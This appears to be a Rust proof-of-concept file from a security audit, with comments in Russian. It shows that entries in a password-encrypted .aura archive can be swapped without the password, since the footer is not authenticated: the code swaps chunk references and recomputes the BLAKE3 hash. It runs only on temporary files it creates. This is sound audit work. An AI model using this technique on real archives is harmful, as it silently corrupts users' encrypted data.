//! Аудит безопасности (2026-12-02): PoC подмены содержимого записей в
//! зашифрованном .aura без знания пароля — футер не аутентифицирован.
//! Временный артефакт аудита, не production-код.
fn main() -> Result<(), String> {
    let base = std::env::temp_dir().join(format!("aura_integrity_poc_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    std::fs::create_dir_all(&base).map_err(|e| e.to_string())?;
    let a = base.join("a.txt");
    let b = base.join("b.txt");
    // одинаковый размер, разное содержимое; сжимаемо, чтобы HYBR реально паковал
    let ta: Vec<u8> = (0..(256 * 1024))
        .map(|i| b'a' + ((i * 7) % 26) as u8)
        .collect();
    let tb: Vec<u8> = (0..(256 * 1024))
        .map(|i| b'A' + ((i * 11) % 26) as u8)
        .collect();
    std::fs::write(&a, &ta).map_err(|e| e.to_string())?;
    std::fs::write(&b, &tb).map_err(|e| e.to_string())?;
    let arc = base.join("victim.aura");
    auraarc_core::aura::compress_aura_pw(&[a.clone(), b.clone()], &arc, 1, Some("pw"))
        .map_err(|e| e.to_string())?;

    let (_idx, fo, fl) = auraarc_core::aura::open_index(&arc).map_err(|e| e.to_string())?;
    let mut bytes = std::fs::read(&arc).map_err(|e| e.to_string())?;
    let footer = &bytes[fo as usize..(fo + fl) as usize];
    // разбор футера: 8 magic + 4 ver + 8 count, затем записи
    let mut p = 20usize;
    let cnt = u64::from_le_bytes(footer[12..20].try_into().unwrap()) as usize;
    let mut slots: Vec<(&str, usize)> = Vec::new();
    for _ in 0..cnt {
        let nlen = u16::from_le_bytes(footer[p..p + 2].try_into().unwrap()) as usize;
        let name = std::str::from_utf8(&footer[p + 2..p + 2 + nlen])
            .unwrap()
            .to_string();
        p += 2 + nlen + 8 + 1 + 8;
        let rcount = u32::from_le_bytes(footer[p..p + 4].try_into().unwrap()) as usize;
        p += 4;
        let first_ref = p;
        for _ in 0..rcount {
            p += 4 + 8 + 4;
        }
        if name == "a.txt" || name == "b.txt" {
            slots.push((Box::leak(name.into_boxed_str()), first_ref));
        }
    }
    if slots.len() != 2 {
        return Err("не нашли обе записи".into());
    }
    let a_ref = footer[slots[0].1..slots[0].1 + 16].to_vec();
    let b_ref = footer[slots[1].1..slots[1].1 + 16].to_vec();
    assert_eq!(
        a_ref[12..16],
        b_ref[12..16],
        "у файлов разная длина — PoC требует равных размеров"
    );
    // меняем ссылки (чанк+смещение+длина) местами прямо в футере
    bytes[fo as usize + slots[0].1..fo as usize + slots[0].1 + 16].copy_from_slice(&b_ref);
    bytes[fo as usize + slots[1].1..fo as usize + slots[1].1 + 16].copy_from_slice(&a_ref);
    // пересчитываем BLAKE3 футера и подкладываем его в трейлер (хеш не аутентифицирован)
    let h = blake3::hash(&bytes[fo as usize..(fo + fl) as usize]);
    let tr = (fo + fl) as usize;
    bytes[tr + 40..tr + 72].copy_from_slice(h.as_bytes());
    std::fs::write(&arc, &bytes).map_err(|e| e.to_string())?;

    let (idx, fo2, fl2) = auraarc_core::aura::open_index(&arc).map_err(|e| e.to_string())?;
    println!(
        "after patch: fo={fo2} fl={fl2} files={:?}",
        idx.files
            .iter()
            .map(|f| (f.name.clone(), f.refs.first().map(|r| r.chunk)))
            .collect::<Vec<_>>()
    );
    println!(
        "before patch files={:?}",
        _idx.files
            .iter()
            .map(|f| (f.name.clone(), f.refs.first().map(|r| r.chunk)))
            .collect::<Vec<_>>()
    );
    let out = base.join("out");
    std::fs::create_dir_all(&out).map_err(|e| e.to_string())?;
    auraarc_core::aura::extract_aura(&arc, &out, &idx, Some("pw"))
        .map_err(|e| format!("extract: {e}"))?;
    let ea = std::fs::read(out.join("a.txt")).map_err(|e| e.to_string())?;
    let eb = std::fs::read(out.join("b.txt")).map_err(|e| e.to_string())?;
    println!("a.txt == b-исходник: {}", ea == tb);
    println!("b.txt == a-исходник: {}", eb == ta);
    println!("a.txt остался прежним: {}", ea == ta);
    let _ = std::fs::remove_dir_all(&base);
    if ea == tb && eb == ta {
        Ok(())
    } else {
        Err("PoC не воспроизвёлся".into())
    }
}
